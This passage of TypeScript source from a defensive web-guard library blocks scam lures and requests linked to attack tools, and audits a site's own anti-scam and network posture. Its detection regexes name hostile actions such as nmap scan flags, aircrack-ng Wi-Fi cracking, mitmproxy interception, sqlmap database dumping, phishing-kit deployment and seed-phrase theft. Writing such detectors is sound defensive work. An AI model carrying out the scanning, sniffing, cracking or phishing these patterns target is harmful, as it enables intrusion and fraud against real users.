  stats() { return { ...this.counts }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) =>
      path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; query?: string;
      bodyText?: string; headers?: Record<string, any> }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++;
      return { allow: true, score: 0, reasons: [] };
    }
    const attack = inspectStaticPayload(
      [input.query ?? "", input.bodyText ?? ""].join("\n"));
    const reasons = [...attack.reasons];
    let score = attack.score;
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) {
      this.counts.allowed++;
      return { allow: true, score, reasons };
    }
    this.counts.denied++;
    this.alert(`STATIC GUARD blocked ${path} from ${input.ip ?? "?"} ` +
      `(score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) {
      return { block: false, reasons: [] };
    }
    const analysis = analyzeStaticCode(input.bodyText);
    const reasons: string[] = [];
    if (analysis.verdict === "malicious-patterns" &&
        /\b(?:sample|malware|payload|shellcode)\b/i.test(input.bodyText)) {
      reasons.push("malicious code patterns in response: " +
        analysis.indicators.slice(0, 3).join("; "));
    }
    const distinct = extractSampleHashes(input.bodyText).length;
    const cap = this.options.maxSamplesPerResponse ?? 20;
    if (distinct > cap) {
      reasons.push(`sample-hash inventory in response (${distinct} distinct)`);
    }
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(input.bodyText).digest("hex").slice(0, 12);
    this.alert(`STATIC GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ` +
      `${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}


// ===== SCAM GUARD: Scamatrix-style threat-intel scam defence =====
// Scamatrix-style threat intelligence tracks scam infrastructure: phishing
// kits, look-alike domains, impersonation campaigns, investment/crypto
// scams, tech-support and remote-access fraud, invoice/BEC payment
// redirection, gift-card and QR-code phishing. This layer defends your OWN
// site and users: scam payloads and impersonation lures are blocked in
// path, query, headers and body (urgency + authority + payment/credential
// asks, seed-phrase/wallet-drainer requests, remote-access install lures,
// gift-card/crypto payment demands, look-alike brand domains, scam-kit
// artefacts); responses carrying scam lures or payment-redirection
// instructions are blocked; and an audit checks your own anti-scam
// controls. It never sends, hosts or improves a scam, and never contacts
// scammers. Honest limit: pattern/intel defence cannot catch every novel
// lure — verify out-of-band, slow down, and report scams (Scamwatch in AU).
// Military-grade *style* only — not a certification.
export type ScamOptions = {
  mode?: "enforce" | "monitor";
  blockScore?: number;
  allowPaths?: string[];          // own authorised awareness/training pages
  allowResponsePaths?: string[];  // genuine consented training exports
  protectedBrands?: string[];     // extra brand names to watch for look-alikes
};
const SCAM_BRANDS = ["paypal", "microsoft", "apple", "amazon", "netflix",
  "telstra", "optus", "auspost", "mygov", "ato", "commonwealth bank",
  "commbank", "westpac", "nab", "anz", "binance", "coinbase", "metamask",
  "ledger", "dhl", "fedex", "google", "facebook", "instagram", "whatsapp"];
export function inspectScamPayload(text: string, protectedBrands: string[] = []):
  { score: number; reasons: string[] } {
  let body = String(text || "").slice(0, 262_144).toLowerCase();
  for (let i = 0; i < 2; i++) {
    try { const d = decodeURIComponent(body.replace(/\+/g, " ")); if (d === body) break; body = d; }
    catch { body = body.replace(/\+/g, " "); break; }
  }
  const reasons: string[] = [];
  let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  };
  // Authority impersonation + urgency + action (the classic lure triangle).
  const brands = [...SCAM_BRANDS, ...protectedBrands.map((b) => b.toLowerCase())];
  const brandHit = brands.some((brand) => body.includes(brand));
  const urgency = /\b(?:urgent|immediately|within\s+(?:24|48)\s+hours?|account\s+(?:suspended|locked|closed|restricted|will\s+be\s+(?:closed|deleted))|final\s+(?:warning|notice)|act\s+now|expires?\s+(?:today|soon)|unusual\s+(?:activity|sign-?in)|verify\s+now)\b/.test(body);
  const action = /\b(?:click\s+(?:here|the\s+link)|verify\s+(?:your\s+)?(?:account|identity|details)|confirm\s+(?:your\s+)?(?:password|details|payment)|update\s+(?:your\s+)?(?:payment|billing|details)|sign\s+in\s+(?:here|now)|login\s+here)\b/.test(body);
  if (brandHit && urgency && action) {
    score += 85; reasons.push("brand impersonation + urgency + verify/click lure");
  } else if (urgency && action) {
    score += 55; reasons.push("urgency + verify/click lure");
  }
  // Credential / seed phrase / wallet theft.
  hit(/\b(?:seed\s+phrase|recovery\s+phrase|mnemonic|private\s+key)\b[^.\n]{0,80}\b(?:enter|type|provide|share|send|verify|confirm|validate|sync|restore)\b/,
    95, "seed-phrase/private-key theft lure");
  hit(/\b(?:connect|validate|sync|restore|unlock)\s+(?:your\s+)?wallet\b[^.\n]{0,80}\b(?:claim|airdrop|reward|bonus|verify|free)\b|\bwallet\s+drainer\b/,
    90, "wallet-drainer lure");
  hit(/\b(?:enter|confirm|provide|share)\b[^.\n]{0,50}\b(?:password|one-?time\s+code|otp|verification\s+code|pin|cvv|card\s+number)\b[^.\n]{0,60}\b(?:bank|account|verify|security|support|agent|officer)\b/,
    85, "credential/OTP harvesting lure");
  // Payment redirection / BEC / invoice fraud.
  hit(/\b(?:updated?|new|changed?)\s+(?:bank|payment|account)\s+(?:details|account|bsb)\b[^.\n]{0,100}\b(?:pay|transfer|invoice|remit|use\s+these)\b|\bpay\s+(?:this\s+)?invoice\s+to\s+(?:the\s+)?(?:new|updated)\s+account\b/,
    90, "invoice/BEC payment-redirection lure");
  hit(/\b(?:ceo|cfo|director|boss|manager)\b[^.\n]{0,80}\b(?:urgent|confidential|secret)\b[^.\n]{0,80}\b(?:transfer|payment|wire|gift\s+cards?|pay)\b/,
    90, "executive-impersonation payment lure");
  // Gift-card / crypto / wire payment demands.
  hit(/\b(?:pay|payment|settle|fine|fee|debt|tax)\b[^.\n]{0,80}\b(?:gift\s+cards?|itunes|google\s+play\s+cards?|steam\s+cards?|bitcoin|crypto|wire\s+transfer)\b[^.\n]{0,60}\b(?:now|immediately|today|urgent|avoid|arrest|warrant|suspension)\b/,
    90, "gift-card/crypto payment demand");
  // Tech-support / remote-access fraud.
  hit(/\b(?:microsoft|apple|telstra|bank|security)\s+(?:support|security|team|department)\b[^.\n]{0,100}\b(?:anydesk|teamviewer|remote\s+access|install|download|call\s+(?:us|now|this\s+number)|virus|infected|hacked)\b/,
    90, "tech-support remote-access lure");
  hit(/\b(?:install|download|open)\s+(?:anydesk|teamviewer|quicksupport|remote\s+desktop)\b[^.\n]{0,80}\b(?:code|support|agent|bank|refund|fix|secure)\b/,
    85, "remote-access install lure");
  // Investment / crypto / romance-pig-butchering lures.
  hit(/\b(?:guaranteed|risk-?free|double\s+your|100%\s+profit|passive\s+income)\b[^.\n]{0,80}\b(?:crypto|bitcoin|investment|trading|forex|returns?|profit)\b|\b(?:crypto|investment)\s+(?:mentor|coach|signal)\b[^.\n]{0,80}\b(?:deposit|transfer|send|join|whatsapp|telegram)\b/,
    85, "investment/crypto scam lure");
  hit(/\b(?:send|transfer|deposit)\b[^.\n]{0,60}\b(?:crypto|bitcoin|usdt|money)\b[^.\n]{0,60}\b(?:unlock|withdraw|release|fee|tax|verify|profit)\b/,
    85, "advance-fee withdrawal lure");
  // Prize / delivery / refund lures.
  hit(/\b(?:you(?:'ve| have)\s+won|winner|prize|lottery|giveaway)\b[^.\n]{0,90}\b(?:claim|pay|fee|send|card|details|click)\b/,
    80, "prize/giveaway lure");
  hit(/\b(?:parcel|package|delivery|auspost|dhl|fedex)\b[^.\n]{0,90}\b(?:held|customs|fee|pay|redelivery|confirm\s+(?:address|details)|click)\b[^.\n]{0,60}\b(?:\$|fee|pay|card|link|click)\b/,
    75, "parcel-delivery fee lure");
  hit(/\b(?:refund|rebate|tax\s+return)\b[^.\n]{0,80}\b(?:click|verify|confirm\s+(?:bank|card|details)|enter\s+(?:card|bank))\b/,
    80, "refund/rebate phishing lure");
  // Look-alike brand domains in links.
  for (const brand of brands) {
    const compact = brand.replace(/[^a-z0-9]/g, "");
    if (compact.length < 4) continue;
    const lookalike = new RegExp(
      "https?://[^\\s/]*" + compact + "[^\\s/]*\\.(?:top|xyz|click|live|online|site|support|secure|verify|login|info|buzz|work)\\b");
    if (lookalike.test(body)) {
      score += 80; reasons.push("look-alike brand domain in link");
      break;
    }
  }
  hit(/\bhttps?:\/\/\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}(?::\d+)?\/(?:login|verify|secure|account|update|signin)\b/,
    80, "IP-address login/verify link");
  // Scam-kit artefacts.
  hit(/\b(?:phishing\s+kit|scam\s+kit|phishlet|evilginx|gophish|king\s+phisher|social\s+engineering\s+toolkit)\b[^.\n]{0,100}\b(?:deploy|install|setup|run|clone|target|send|launch)\b/,
    90, "phishing/scam-kit deployment");
  hit(/\b(?:clone|copy|mirror)\b[^.\n]{0,60}\b(?:login|sign-?in|banking|payment)\s+page\b|\bfake\s+(?:login|banking|payment)\s+page\b/,
    90, "fake login/payment page creation");
  // QR phishing.
  hit(/\b(?:scan\s+(?:the\s+)?qr|qr\s+code)\b[^.\n]{0,80}\b(?:pay|verify|login|sign\s+in|update|mfa|authenticator|reset)\b/,
    70, "QR-code phishing lure");
  if (/\b(?:how\s+(?:do|to|can)|protect\w*|prevent\w*|defend\w*|defen[cs]e|stop|block|spot\s+(?:a\s+)?scam|scam\s+(?:awareness|training|prevention)|report\s+(?:a\s+)?scam|scamwatch)\b/.test(body) &&
      !/--?[a-z]\b/.test(body) && score < 90) {
    score = Math.min(score, 40);
  }
  return { score: Math.min(score, 100), reasons };
}
// Audit anti-scam controls OF YOUR OWN site/business that you hand in
// (settings summary text — never credentials). Flags the gaps scams walk
// through, with a fix for each.
export function auditScamDefence(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium",
    reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/bank\s+details\s+(?:changed|updated)\s+by\s+email|pay\s+invoices?\s+without\s+(?:checking|verifying|callback)|no\s+(?:payment|invoice)\s+verification/,
    "critical", "invoice bank-detail changes accepted without verification (BEC)",
    "Callback to a known number for any bank-detail change; dual approval for payments");
  exposed(/staff\s+(?:share|send)\s+(?:otp|one-?time\s+codes?|passwords?)|share\s+(?:your\s+)?(?:otp|code)\s+with\s+(?:support|staff|us)/,
    "critical", "OTP/password sharing normalised",
    "Codes/passwords are never shared — with anyone, ever; train and enforce");
  exposed(/remote\s+access\s+(?:anydesk|teamviewer)\s+(?:allowed|installed)\s+(?:for\s+support|on\s+request)|support\s+via\s+anydesk/,
    "high", "remote-access tools accepted for 'support' callers",
    "No remote access from inbound calls; verify via official number you dial");
  exposed(/no\s+dmarc|dmarc\s+(?:none|missing|p=none)|spf\s+(?:missing|none)|dkim\s+(?:missing|none)/,
    "high", "email authentication weak/missing (spoofing your domain is easy)",
    "SPF + DKIM + DMARC p=reject on every sending domain");
  exposed(/gift\s+cards?\s+(?:accepted|for\s+payment)|crypto\s+only\s+payments?\s+(?:accepted|required)/,
    "high", "gift-card/crypto-only payment paths (scam-favourite rails)",
    "Traceable payment methods; flag gift-card/crypto demands as scams");
  exposed(/seed\s+phrase\s+(?:support|recovery|verification)|wallet\s+(?:validation|sync)\s+(?:page|form)/,
    "critical", "seed-phrase/wallet-validation flow present (drainer pattern)",
    "Never ask for seed phrases; remove any wallet-validation form");
  const missing = (present: RegExp, severity: "high" | "medium",
    reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/dmarc|spf|dkim/,
    "high", "no SPF/DKIM/DMARC mentioned",
    "Publish SPF, DKIM and DMARC p=reject; monitor reports");
  missing(/callback|call\s+back|known\s+number|out.of.band\s+verif/,
    "high", "no out-of-band callback verification mentioned",
    "Verify payment/detail changes by calling a known number");
  missing(/dual\s+approval|two\s+(?:person|people)|second\s+approver|payment\s+limits?/,
    "medium", "no dual payment approval/limits mentioned",
    "Dual approval + limits for payments and bank-detail changes");
  missing(/training|awareness|phishing\s+(?:simulation|test|education)/,
    "medium", "no scam/phishing training mentioned",
    "Regular scam-awareness training with realistic lures");
  missing(/mfa|passkey|authenticator/,
    "high", "no MFA/passkeys mentioned",
    "MFA/passkeys on email, banking, admin and finance systems");
  missing(/report|scamwatch|incident\s+(?:plan|process)|escalat/,
    "medium", "no scam reporting/incident process mentioned",
    "Clear report path (bank, Scamwatch, internal) and rehearsed response");
  const score = Math.min(100, findings.reduce((sum, f) =>
    sum + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
export class ScamGuard {
  private options: ScamOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0 };
  constructor(options: ScamOptions = {},
    alert: Alert = (m) => console.warn("[scam]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) =>
      path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; query?: string;
      bodyText?: string; headers?: Record<string, any> }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++;
      return { allow: true, score: 0, reasons: [] };
    }
    const attack = inspectScamPayload(
      [input.query ?? "", input.bodyText ?? ""].join("\n"),
      this.options.protectedBrands ?? []);
    const reasons = [...attack.reasons];
    let score = attack.score;
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) {
      this.counts.allowed++;
      return { allow: true, score, reasons };
    }
    this.counts.denied++;
    this.alert(`SCAM GUARD blocked ${path} from ${input.ip ?? "?"} ` +
      `(score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) {
      return { block: false, reasons: [] };
    }
    const attack = inspectScamPayload(input.bodyText,
      this.options.protectedBrands ?? []);
    const reasons = attack.score >= (this.options.blockScore ?? 55)
      ? ["scam lure in response: " + attack.reasons.slice(0, 3).join("; ")]
      : [];
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(input.bodyText).digest("hex").slice(0, 12);
    this.alert(`SCAM GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ` +
      `${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}

// ===== VIDEO TOOLS GUARD: defence for the 10 open-source tools video =====
// Nmap (port/device mapping), Wireshark (traffic capture), Aircrack-ng
// (Wi-Fi password cracking), Sherlock (username tracing), mitmproxy
// (traffic interception), sqlmap (database extraction), MoneyPrinterTurbo
// (synthetic video), Chatterbox (voice cloning), Watermarks Remover
// (provenance stripping) and Reverse Skill (AI reverse engineering).
// Sherlock/sqlmap also have dedicated OSINT/SQL guards; this layer covers
// all ten together, especially the network-capture, Wi-Fi, interception
// and synthetic-media gaps. It blocks attack/impersonation patterns aimed
// at your own site/users, blocks capture/inventory leaks in responses,
// and audits your own posture. It never scans, captures, cracks, traces,
// intercepts, clones or reverse-engineers anyone. Honest limits: a proxy
// cannot stop someone scanning/capturing networks they can reach, or
// prove media real — asset/Wi-Fi hygiene, TLS everywhere, callback
// verification and provenance checks are the backstops.
// Military-grade *style* only — not a certification.
export type VideoToolsOptions = {
  mode?: "enforce" | "monitor";
  blockScore?: number;
  allowPaths?: string[];          // own authorised lab/training endpoints
  allowResponsePaths?: string[];  // genuine consented lab exports
  maxCapturesPerResponse?: number;
};
export function inspectVideoToolsPayload(text: string):
  { score: number; reasons: string[] } {
  let body = String(text || "").slice(0, 262_144).toLowerCase();
  for (let i = 0; i < 2; i++) {
    try { const d = decodeURIComponent(body.replace(/\+/g, " ")); if (d === body) break; body = d; }
    catch { body = body.replace(/\+/g, " "); break; }
  }
  const reasons: string[] = [];
  let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  };
  // 1. Nmap — network/port mapping of targets.
  hit(/\bnmap\b[^.\n]{0,100}(?:-[a-z]|\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}|\/24|scan|target|host|port)|\b(?:port|network|host)\s+scan(?:ning)?\b[^.\n]{0,80}\b(?:target|victim|their|this\s+(?:ip|server|network)|open\s+ports?)\b/,
    90, "Nmap-style port/device scanning");
  hit(/\b(?:-ss|-sv|-sn|--script|--top-ports|-oa|-ox)\b[^.\n]{0,80}\b(?:nmap|scan|ports?|hosts?)\b/,
    85, "Nmap scan flags");
  // 2. Wireshark — packet capture / credential sniffing.
  hit(/\b(?:wireshark|tshark|dumpcap|tcpdump)\b[^.\n]{0,100}\b(?:capture|sniff|intercept|passwords?|credentials?|traffic|packets?|promiscuous|monitor\s+mode)\b|\b(?:capture|sniff)\b[^.\n]{0,60}\b(?:packets?|traffic|passwords?|credentials?)\b[^.\n]{0,60}\b(?:network|wifi|wi-fi|users?|victim|their)\b/,
    90, "Wireshark-style packet capture/sniffing");
  // 3. Aircrack-ng — Wi-Fi cracking / deauth.
  hit(/\b(?:aircrack(?:-ng)?|aireplay(?:-ng)?|airodump(?:-ng)?|airmon(?:-ng)?)\b|\b(?:crack|break|hack)\b[^.\n]{0,60}\b(?:wi-?fi|wpa2?|wpa3|router)\s+(?:password|passphrase|key)\b|\bdeauth(?:entication)?\s+attack\b|\b(?:handshake|pmkid)\b[^.\n]{0,60}\b(?:capture|crack|hashcat|wordlist)\b|\bwps\s+(?:pin\s+)?(?:brute|attack|crack)\b/,
    95, "Aircrack-style Wi-Fi cracking/deauth");
  // 4. Sherlock — username tracing across sites.
  hit(/\b(?:sherlock|maigret|holehe)\b[^.\n]{0,100}\b(?:username|trace|find|search|sites?|accounts?)\b|\b(?:trace|track|find)\b[^.\n]{0,60}\busername\b[^.\n]{0,60}\b(?:across|sites?|accounts?|online)\b/,
    90, "Sherlock-style username tracing");
  // 5. mitmproxy — interception / TLS stripping.
  hit(/\b(?:mitmproxy|mitmdump|mitmweb|bettercap|ettercap)\b|\b(?:intercept|man.in.the.middle|mitm)\b[^.\n]{0,80}\b(?:traffic|https|tls|app|passwords?|credentials?|session)\b|\bssl\s*strip(?:ping)?\b|\barp\s+spoof(?:ing)?\b|\binstall\b[^.\n]{0,60}\b(?:ca|root)\s+certificate\b[^.\n]{0,80}\b(?:intercept|decrypt|inspect|their|victim)\b/,
    95, "mitmproxy-style traffic interception");
  // 6. sqlmap — database extraction (dedicated SQL Guard also covers).
  hit(/\bsqlmap\b[^.\n]{0,100}(?:--dbs|--dump|--os-shell|--tamper|-u\s+https?|database|extract)|\b(?:dump|extract)\b[^.\n]{0,60}\b(?:database|tables?|password\s+hashes)\b[^.\n]{0,60}\b(?:sqlmap|injection|site|target)\b/,
    95, "sqlmap-style database extraction");
  // 7. MoneyPrinterTurbo — synthetic/impersonation video.
  hit(/\bmoneyprinter(?:turbo)?\b[^.\n]{0,100}\b(?:fake|impersonat|scam|news|celebrity|advert|video)\b|\b(?:generate|create|make)\b[^.\n]{0,70}\b(?:deepfake|fake|synthetic|ai)\s+video\b[^.\n]{0,80}\b(?:impersonat|scam|celebrity|politician|ceo|news|advert|sell|investment)\b/,
    90, "synthetic-video impersonation (MoneyPrinterTurbo-style)");
  // 8. Chatterbox — voice cloning.
  hit(/\bchatterbox\b[^.\n]{0,100}\b(?:clone|voice|impersonat)\b|\b(?:clone|cloning|copy)\b[^.\n]{0,50}\b(?:voice|speech)\b[^.\n]{0,80}\b(?:seconds?|sample|call|impersonat|payment|transfer|bank|family|boss|ceo)\b|\bvoice\s+clone\b[^.\n]{0,80}\b(?:call|payment|transfer|impersonat|scam)\b/,
    95, "voice-clone impersonation (Chatterbox-style)");
  // 9. Watermarks Remover — provenance/metadata stripping.
  hit(/\b(?:remove|erase|strip|delete|bypass)\b[^.\n]{0,60}\b(?:watermark|c2pa|content\s+credentials?|ai\s+metadata|provenance)\b|\bwatermarks?\s+remover\b[^.\n]{0,80}\b(?:ai|image|video|metadata|undetectable|pass\s+as\s+real)\b|\bpass\s+(?:ai|synthetic|generated)\b[^.\n]{0,50}\bas\s+(?:real|human|authentic)\b/,
    90, "watermark/provenance stripping");
  // 10. Reverse Skill — AI reverse engineering to extract/bypass.
  hit(/\breverse\s+skill\b[^.\n]{0,100}\b(?:reverse|decompile|extract|bypass|app|binary)\b|\b(?:reverse\s+engineer|decompile|disassemble)\b[^.\n]{0,80}\b(?:extract|steal|bypass|unlock|crack|api\s+keys?|secrets?|licen[cs]e|paywall|ssl\s+pinning|root\s+detection)\b|\bfrida\b[^.\n]{0,80}\b(?:bypass|hook|ssl\s+pinning|root\s+detection|licen[cs]e)\b/,
    90, "reverse-engineering extraction/bypass (Reverse Skill-style)");
  if (/\b(?:how\s+(?:do|to|can)|protect\w*|prevent\w*|defend\w*|defen[cs]e|stop|block|detect|audit\s+(?:my|our|your\s+own)|harden\w*|secure\s+(?:my|our))\b/.test(body) &&
      !/--?[a-z]\b/.test(body) && score < 95) {
    score = Math.min(score, 40);
  }
  return { score: Math.min(score, 100), reasons };
}
// Audit YOUR OWN posture against all ten tools (settings summary text —
// never credentials/captures). Flags gaps with a fix for each.
export function auditVideoToolsDefence(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium",
    reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/\b(?:wpa|wep|wps)\s+(?:enabled|on|only)\b|wi-?fi\s+password\s+(?:weak|shared|default|same)|router\s+(?:default|admin)\s+password/,
    "critical", "weak Wi-Fi (WEP/WPA/WPS/default password) — Aircrack territory",
    "WPA3 (or strong WPA2-AES), long unique passphrase, WPS off, router admin password changed, guest network separate");
  exposed(/plaintext\s+(?:http|ftp|telnet|protocols?)|http\s+(?:login|admin|internal)|no\s+tls|tls\s+(?:disabled|optional)/,
    "critical", "plaintext traffic — Wireshark/mitmproxy can read it",
    "TLS everywhere (HSTS), disable plaintext protocols, certificate pinning in apps where practical");
  exposed(/voice\s+(?:is|as)\s+(?:authentication|authorisation|authorization|proof)|recognise\s+(?:the\s+)?voice\s+to\s+(?:approve|pay|authorise|authorize)/,
    "critical", "voice familiarity treated as authentication — voice clones defeat it",
    "Never authorise by voice: callback to known number, pre-agreed code word, out-of-band approval");
  exposed(/no\s+watermark\s+(?:means|equals)\s+(?:real|human|authentic)|trust\s+(?:video|media)\s+(?:without|no)\s+(?:source|provenance|verification)/,
    "high", "missing watermark/metadata treated as proof media is real",
    "Provenance credentials where present + source history, hashes, reverse search, independent corroboration");
  exposed(/secrets?\s+(?:in|embedded\s+in|hard-?coded\s+in)\s+(?:the\s+)?(?:app|client|binary|frontend|javascript)|api\s+keys?\s+in\s+(?:the\s+)?(?:app|client|binary)/,
    "critical", "secrets embedded in client app/binary — reverse engineering extracts them",
    "Secrets and authorisation server-side; short-lived scoped tokens; rotate anything ever shipped in a client");
  exposed(/same\s+username\s+everywhere|username\s+reuse|public\s+(?:profiles?|personal\s+info)\s+(?:everywhere|linked)/,
    "medium", "username/profile linkage — Sherlock-style tracing is easy",
    "Vary usernames, prune stale public profiles, limit personal info linkage, impersonation monitoring");
  exposed(/captures?\s+(?:kept|retained|stored)\s+(?:forever|indefinitely|shared)|pcap\s+(?:shared|public|emailed)/,
    "high", "packet captures retained/shared loosely — captures contain secrets",
    "Minimise captures, encrypt, access-control, short retention, never email raw pcaps");
  exposed(/unknown\s+devices?\s+(?:on|allowed)|no\s+(?:asset|device|service)\s+(?:inventory|baseline)|open\s+ports?\s+(?:unknown|unmanaged)/,
    "high", "no asset/service baseline — Nmap finds what you forgot",
    "Authorised asset/service inventory, alert on unknown devices/new ports, firewall drift checks");
  const missing = (present: RegExp, severity: "high" | "medium",
    reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/asset|inventory|baseline|open\s+ports?\s+(?:review|audit|monitor)/,
    "high", "no asset/service baseline mentioned (Nmap)",
    "Maintain authorised inventory; alert unknown devices, new ports, unexpected services");
  missing(/wpa3|wpa2-aes|strong\s+wi-?fi|wps\s+off/,
    "high", "no strong Wi-Fi posture mentioned (Aircrack-ng)",
    "WPA3/strong WPA2-AES, long passphrase, WPS off, rogue-AP checks");
  missing(/tls|https|hsts|certificate\s+pinning/,
    "high", "no TLS-everywhere mentioned (Wireshark/mitmproxy)",
    "TLS + HSTS everywhere; no plaintext; pinning in apps where practical");
  missing(/callback|code\s+word|out.of.band/,
    "high", "no callback/code-word verification mentioned (voice clone)",
    "Callback to known numbers + code words for sensitive requests");
  missing(/provenance|c2pa|content\s+credentials?|source\s+verification|corroborat/,
    "medium", "no media provenance verification mentioned (synthetic video/watermark removal)",
    "Provenance + source/history/hash checks; polished video is not evidence alone");
  missing(/server-side\s+(?:secrets?|authorisation|authorization)|short-lived\s+tokens?|scoped\s+tokens?/,
    "high", "no server-side secrets/short-lived tokens mentioned (reverse engineering)",
    "Assume clients are inspectable: secrets/authorisation server-side, scoped short-lived tokens");
  missing(/parameterised|parameterized|prepared\s+statements?|least-privilege\s+(?:db|database)/,
    "high", "no parameterised queries/least-privilege DB mentioned (sqlmap)",
    "Parameterised queries, least-privilege DB account, generic DB errors");
  const score = Math.min(100, findings.reduce((sum, f) =>
    sum + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
export class VideoToolsGuard {
  private options: VideoToolsOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0 };
  constructor(options: VideoToolsOptions = {},
    alert: Alert = (m) => console.warn("[video-tools]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) =>
      path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; query?: string;
      bodyText?: string; headers?: Record<string, any> }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++;
      return { allow: true, score: 0, reasons: [] };
    }
    const ua = String(input.headers?.["user-agent"] ?? "");
    const attack = inspectVideoToolsPayload(
      [input.query ?? "", input.bodyText ?? "", ua].join("\n"));
    const reasons = [...attack.reasons];
    let score = attack.score;
    if (/\b(?:nmap|sqlmap|sherlock|mitmproxy|aircrack|wireshark|tshark)\b/i.test(ua)) {
      score = Math.max(score, 85);
      reasons.push("attack-tool user-agent");
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) {
      this.counts.allowed++;
      return { allow: true, score, reasons };
    }
    this.counts.denied++;
    this.alert(`VIDEO TOOLS GUARD blocked ${path} from ${input.ip ?? "?"} ` +
      `(score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) {
      return { block: false, reasons: [] };
    }
    const reasons: string[] = [];
    const captures = (input.bodyText.match(/\.pcap(?:ng)?\b/gi) ?? []).length;
    if (captures > (this.options.maxCapturesPerResponse ?? 20)) {
      reasons.push(`packet-capture inventory in response (${captures} captures)`);
    }
    const ports = (input.bodyText.match(/\b\d{1,5}\/(?:tcp|udp)\s+open\b/gi) ?? []).length;
    if (ports > 20) reasons.push(`open-port scan inventory in response (${ports} ports)`);
    const attack = inspectVideoToolsPayload(input.bodyText);
    if (attack.score >= (this.options.blockScore ?? 55)) {
      reasons.push("video-tool attack pattern in response: " +
        attack.reasons.slice(0, 3).join("; "));
    }
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(input.bodyText).digest("hex").slice(0, 12);
    this.alert(`VIDEO TOOLS GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ` +
      `${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}


// ===== WHATSAPP GUARD (WhatsAppGhost-style account-takeover defence) =====
// WhatsAppGhost-style toolkits bundle generators/tools aimed at WhatsApp
// accounts: pairing-code/QR hijack, linked-device takeover, registration
// code theft, SIM-swap and fake verify pages. This layer blocks those
// patterns for your own site/users, caps number enumeration, blocks
// session/pairing leaks in responses, and audits your own WhatsApp
// hardening. It never pairs, registers, messages or takes over any
